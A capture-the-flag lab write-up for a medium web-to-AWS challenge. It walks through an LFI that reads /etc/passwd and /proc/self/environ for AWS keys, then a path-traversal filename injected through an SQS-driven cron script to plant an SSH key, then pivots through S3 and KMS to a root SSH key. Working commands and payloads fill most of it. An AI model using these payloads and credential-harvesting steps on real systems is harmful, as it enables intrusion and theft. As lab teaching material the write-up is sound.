# Queued — Challenge Lab Writeup
# Difficulty: Medium
# Target: 32.197.179.54
# Category: Web → Cloud (AWS) → Privilege Escalation
# Flags: User + Root


🎯 Objective
A small Software Development company hired us to assess their web and cloud security posture. We must obtain an initial foothold and escalate privileges within the EC2 instance running the application. Flags are planted within the EC2 instance. Retrieve both to demonstrate impact.

🔍 Initial Enumeration
#### Port Scanning
We start with an Nmap service/version scan against the target IP:

    nmap -sCV 32.197.179.54

Command breakdown:
- sC — runs the default set of NSE (Nmap Scripting Engine) scripts for service detection and common checks.
- sV — probes open ports to determine service/version information.

Result:

    PORT     STATE SERVICE
    22/tcp   open  ssh
    8080/tcp open  http-proxy

Two ports are open: 22 (SSH) and 8080 (HTTP). The web application on port 8080 is our primary attack surface.

#### Web Application Recon
Browsing to http://32.197.179.54:8080/ we are met with a custom CMS called ♡ Nyan CMS, with a homepage, an Editor page, and a file listing.

The Editor feature ("♡ Little Editor") lets us write text and save it to a file, and the homepage lists saved files (e.g., test.html).


After saving a test file, the application confirms the file was written and exposes a URL of the form:

    http://32.197.179.54:8080/editor?file=test.html

The file GET parameter takes a filename as its value. Because the application saves and reads files locally, this parameter is a strong candidate for Local File Inclusion (LFI) — if the filename is not sanitized, we may be able to traverse out of the content folder.

🚪 Foothold — Local File Inclusion (LFI)
#### Confirming the LFI
We test path traversal by supplying ../../../etc/passwd as the file value:

    http://32.197.179.54:8080/editor?file=../../../etc/passwd

The application returns the contents of /etc/passwd, confirming unauthenticated path traversal / LFI. The ../ sequences escape the application's content folder and read arbitrary files readable by the web process.

Notable users in /etc/passwd:

    ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
    gregor:x:1001:1001::/home/gregor:/bin/bash

The web process runs as www-data:

    www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin

#### Reading the Web Process Environment
A classic LFI target is /proc/self/environ, which exposes the environment variables of the process handling our request:

    http://32.197.179.54:8080/editor?file=../../../proc/self/environ

Output (trimmed):

    USER=www-data
    HOME=/var/www
    AWS_ACCESS_KEY_ID=AKIA55AN5U6XNWZF6O****
    AWS_SECRET_ACCESS_KEY=yzrQHFaLXUJ00A7vc86rEHipLj1+5Y4w3q7DkJ****
    AWS_DEFAULT_REGION=us-east-1

This leaks AWS credentials for the web application's IAM user. We export them locally:

    export AWS_ACCESS_KEY_ID="AKIA55AN5U6XNWZF6O****"
    export AWS_SECRET_ACCESS_KEY="yzrQHFaLXUJ00A7vc86rEHipLj1+5Y4w3q7DkJ****"
    export AWS_DEFAULT_REGION="us-east-1"

Verifying the AWS Identity

    aws sts get-caller-identity

Command breakdown: sts get-caller-identity returns the identity (ARN) associated with the current credentials — the standard "who am I" call in AWS.

Output:

    {
        "UserId": "AIDA55AN5U6XJ2DLZXC66",
        "Account": "955659429806",
        "Arn": "arn:aws:iam::955659429806:user/web"
    }

We are IAM user web in account 955659429806.

#### Enumerating Permissions
Attempting to enumerate IAM policies is explicitly denied:

    aws iam list-attached-user-policies --user-name web
    aws iam list-user-policies --user-name web

Both return AccessDenied ... with an explicit deny in an identity-based policy. IAM is off the table — but the lab name "Queued" hints at a queue service. We enumerate SQS:

    aws sqs list-queues

Output:

    {
        "QueueUrls": [
            "https://sqs.us-east-1.amazonaws.com/955659429806/reports"
        ]
    }

A queue named reports exists, and web can list it. (SQS is API-only, so browsing the URL returns 404 — that is expected.)

🔎 Local Enumeration via LFI — Cron & Script
#### Reading /etc/crontab

    http://32.197.179.54:8080/editor?file=../../../etc/crontab

The relevant entry:

    */1 * * * *     gregor  /bin/bash /opt/report.sh

User gregor runs /opt/report.sh every minute via cron.

#### Reading the Script

    http://32.197.179.54:8080/editor?file=../../../opt/report.sh

Contents:

    #!/bin/bash
    # Expected message body: filename=report.txt, content=malicious activity

    report=$(aws sqs receive-message \
        --queue-url 'https://sqs.us-east-1.amazonaws.com/955659429806/reports' \
        --region 'us-east-1' \
        --query 'Messages[0].Body' \
        --output text)

    if [[ -n "$report" && "$report" != "None" ]]; then
        filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
        content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

        echo "$content" > "/home/gregor/reports/$filename"
    fi

What the script does:

- Receives a message from the reports SQS queue.
- Parses filename= and content= from the message body.
- Writes $content to /home/gregor/reports/$filename as user gregor.

The vulnerability: $filename is used unsanitized in the output path. Because the cron job runs as gregor, we can inject ../ into the filename to write files anywhere gregor has write access — including gregor's .ssh/authorized_keys. The queue is the injection point; we are the producer, and the cron job is the consumer.

🔑 Exploiting the Cron + SQS Chain
#### Generating an SSH Key Pair
On our machine:

    ssh-keygen -q -N '' -f sshkey
Command breakdown:

- q — quiet mode.
- N '' — no passphrase (empty), so the key can be used non-interactively.
- f sshkey — output key file name (private sshkey, public sshkey.pub).

#### Sending the Malicious Message to SQS
We craft a message body with a traversal payload in filename and our public key as content:

    aws sqs send-message \
    --queue-url https://sqs.us-east-1.amazonaws.com/955659429806/reports \
    --message-body "filename=../.ssh/authorized_keys, content=$(cat sshkey.pub)"

Command breakdown:

- send-message — publishes a message to the queue.
- queue-url — the target queue (from list-queues).
- message-body — our payload. filename=../.ssh/authorized_keys resolves to /home/gregor/reports/../.ssh/authorized_keys → /home/gregor/.ssh/authorized_keys. content=$(cat sshkey.pub) embeds our real public key.

Output:

    {
        "MD5OfMessageBody": "8d02c037de63bc8284ba67e543cc559b",
        "MessageId": "e8715d1c-8e5c-46ae-946b-eccdc92fa0f2"
    }

Within one minute the cron job fires, consumes the message as gregor, and writes our key into gregor's authorized_keys.

💡 Note on timing: The write happens on the next cron tick. If SSH fails immediately, wait a full 1–2 minutes and retry — or confirm the write via LFI:
http://32.197.179.54:8080/editor?file=../../../home/gregor/.ssh/authorized_keys

#### SSH as gregor
    chmod 600 sshkey
    ssh -i sshkey gregor@32.197.179.54


We land a shell as gregor:

    gregor@ip-10-20-1-97:~$ id
    uid=1000(gregor) gid=1000(gregor) groups=1000(gregor),100(users)

🚩 User Flag
In gregor's home directory, user.txt is root-owned but world-readable:

    cat ~/user.txt
    text
    6455efc98c9902567ebaccc61dc1712****
    ✅ User flag: 6455efc98c9902567ebaccc61dc1712****

☁️ Cloud Pivot — gregor's AWS Credentials
gregor has a .aws directory in their home folder:

    ls -la ~
    cat ~/.aws/credentials

Output:

    [default]
    aws_access_key_id=AKIA55AN5U6XL7E6J3Q****
    aws_secret_access_key=AuLhqnfOMUZANQqoEDEPoeoO8ac7EAQToVPk4Vc****
The AWS CLI in gregor's session automatically loads these credentials (default profile).

#### Enumerating S3
    bash
    aws s3 ls
Command breakdown: lists all S3 buckets visible to the current credentials.

Output:

    2026-12-09 07:53:08 backups-6277953c


Listing the bucket:

    aws s3 ls s3://backups-6277953c

Output:

                            PRE nyan-cms/
    2026-12-09 07:53:13        897 access.enc
Download the encrypted file:

    aws s3 cp s3://backups-6277953c/access.enc -


    {
    "CiphertextBlob": "AQICAHhRkUjDwXKlQ/LJbONLBWIgvSHY8GiMDuzVsd792dbvvwFxlYkjkOf6BFbAvwOQy3sBAAAB9zCCAfMGCSqGSIb3DQEHBqCCAeQwggHgAgEAMIIB2QYJKoZIhvcNAQcB...<snip>...",
    "EncryptionAlgorithm": "SYMMETRIC_DEFAULT",
    "KeyId": "arn:aws:kms:us-east-1:955659429806:key/2914e09b-d18a-4c1d-9e72-b9071bdeed3a"
    }

The blob is a KMS-encrypted ciphertext (kms:v3:...). If gregor's role has kms:Decrypt on that key, we can recover the plaintext.

#### Decrypting with KMS
    
    aws kms decrypt \
    --ciphertext-blob fileb://<(echo -n "<CiphertextBlob>" | base64 -d) \
    --output text --query Plaintext | base64 -d

Command breakdown:

- kms decrypt — decrypts ciphertext using a KMS key (permission-controlled).

- --ciphertext-blob fileb://<(...) — fileb:// reads binary data from a file; the <( ... ) process substitution feeds the raw (base64-decoded) blob. KMS expects the binary ciphertext, not the base64 JSON wrapper.

- echo -n "<blob>" | base64 -d — decodes the base64 CiphertextBlob string to raw bytes.

- --output text --query Plaintext — extracts only the Plaintext field (itself base64) from the response.
- | base64 -d — decodes the returned plaintext.

Output — an OpenSSH private key:

    -----BEGIN OPENSSH PRIVATE KEY-----
    b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
    QyNTUxOQAAACAjbNweMPmvr+84jy8WSjtK5loluipYTe/vPnQG5IKiEAAAAJAFTrNQBU6z
    UAAAAAtzc2gtZWQyNTUxOQAAACAjbNweMPmvr+84jy8WSjtK5loluipYTe/vPnQG5IKiEA
    AAAEAZyHOTUwUdc82H7yvvHr0JOubGZ+WQ6AfMsSAfKOZnqCNs3B4w+a+v7ziPLxZKO0rm
    WiW6KlhN7+8+dAbkgqIQAAAAC3Jvb3RAcXVldWVkAQI=
    -----END OPENSSH PRIVATE KEY-----

The key comment (root@queued) confirms this is the root user's SSH private key.

👑 Root Privilege Escalation
Save the decrypted key and lock down permissions:

    cat > /tmp/root_key << 'EOF'
    -----BEGIN OPENSSH PRIVATE KEY-----
    b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
    ...<snip>...
    -----END OPENSSH PRIVATE KEY-----
    EOF
    chmod 600 /tmp/root_key

SSH as root:

    ssh -i /tmp/root_key root@32.197.179.54

We land as root:

    root@ip-10-20-1-97:~#

🚩 Root Flag
    cat /root/root.txt
    f33109e01d99d64775459d1dd41d593****
